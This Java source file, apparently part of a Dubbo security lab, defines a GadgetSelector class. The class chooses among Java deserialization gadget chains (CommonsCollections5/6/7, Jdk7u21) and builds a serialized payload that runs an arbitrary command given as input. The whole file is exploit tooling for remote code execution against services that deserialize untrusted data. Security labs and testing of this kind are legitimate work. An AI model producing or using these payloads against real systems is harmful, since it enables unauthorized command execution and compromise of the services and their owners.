package org.dubbo.sec.lab.common.payload;

import java.util.ArrayList;
import java.util.List;

public class GadgetSelector {
    private final List<GadgetChain> chains = new ArrayList<>();

    public GadgetSelector() {
        chains.add(new CommonsCollections5());
        chains.add(new CommonsCollections6());
        chains.add(new CommonsCollections7());
        chains.add(new Jdk7u21());
    }

    public List<GadgetChain> getAvailableChains() {
        List<GadgetChain> available = new ArrayList<>();
        for (GadgetChain chain : chains) {
            if (chain.isAvailable()) {
                available.add(chain);
            }
        }
        return available;
    }

    public GadgetChain selectBest() {
        List<GadgetChain> available = getAvailableChains();
        if (available.isEmpty()) {
            throw new RuntimeException(
                "No gadget chain available. Add commons-collections:3.2.1 to classpath for CC5/CC6/CC7 chains.");
        }
        for (GadgetChain chain : available) {
            if ("CommonsCollections6".equals(chain.getName())) return chain;
        }
        for (GadgetChain chain : available) {
            if ("CommonsCollections5".equals(chain.getName())) return chain;
        }
        return available.get(0);
    }

    public byte[] createPayload(String command) throws Exception {
        GadgetChain chain = selectBest();
        System.out.println("[+] Selected gadget chain: " + chain.getName());
        return chain.getPayload(command);
    }

    public void printAvailable() {
        System.out.println("=== Available Gadget Chains ===");
        for (GadgetChain chain : chains) {
            System.out.println("  " + chain.getName() + ": " + (chain.isAvailable() ? "AVAILABLE" : "unavailable"));
        }
    }
}
